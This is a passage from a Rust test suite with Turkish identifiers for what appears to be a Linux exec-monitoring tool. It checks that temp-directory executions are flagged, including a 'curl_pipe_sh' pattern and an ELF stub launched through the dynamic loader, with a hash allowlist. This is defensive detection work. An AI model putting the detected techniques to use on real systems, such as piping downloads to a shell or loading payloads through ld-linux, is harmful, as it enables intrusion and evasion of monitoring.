            let o = exec_degerlendir(&s, &i).unwrap_or_else(|| panic!("{arg} işaretlenmeli"));
            assert!(o.var_mi("gecici_dizin") && o.var_mi("curl_pipe_sh"), "{arg}");
        }
        // FIFO: beklemeden geçilir.
        let fifo = std::ffi::CString::new(d.join("f").to_str().unwrap()).unwrap();
        unsafe { libc::mkfifo(fifo.as_ptr(), 0o600) };
        let mut s = surec("/usr/bin/bash", &["bash", d.join("f").to_str().unwrap()]);
        s.pid = pid;
        let bas = std::time::Instant::now();
        let _ = exec_degerlendir(&s, &i);
        assert!(bas.elapsed() < std::time::Duration::from_secs(2), "FIFO'da beklememeli");
        // Dinamik bağlayıcıyla geçici dizinden ELF: engelle'de durdurulacak.
        std::fs::write(d.join("yuk"), b"\x7fELF\x02\x01\x01").unwrap();
        let mut s = surec("/usr/lib64/ld-linux-x86-64.so.2", &["ld-linux-x86-64.so.2", d.join("yuk").to_str().unwrap()]);
        s.pid = pid;
        s.ad = "ld-linux-x86-64".into();
        let o = exec_degerlendir(&s, &i).expect("bağlayıcı hedefi işaretlenmeli");
        assert!(o.var_mi("gecici_dizin"));
        assert!(yukleyici_durdurulmali(&o, &i));
        let h = o.veri["sha256"].as_str().unwrap().to_string();
        assert!(!yukleyici_durdurulmali(&o, &Izinler::ayristir(&format!("dosya {h}"))));
        std::fs::remove_dir_all(&d).unwrap();
    }
}
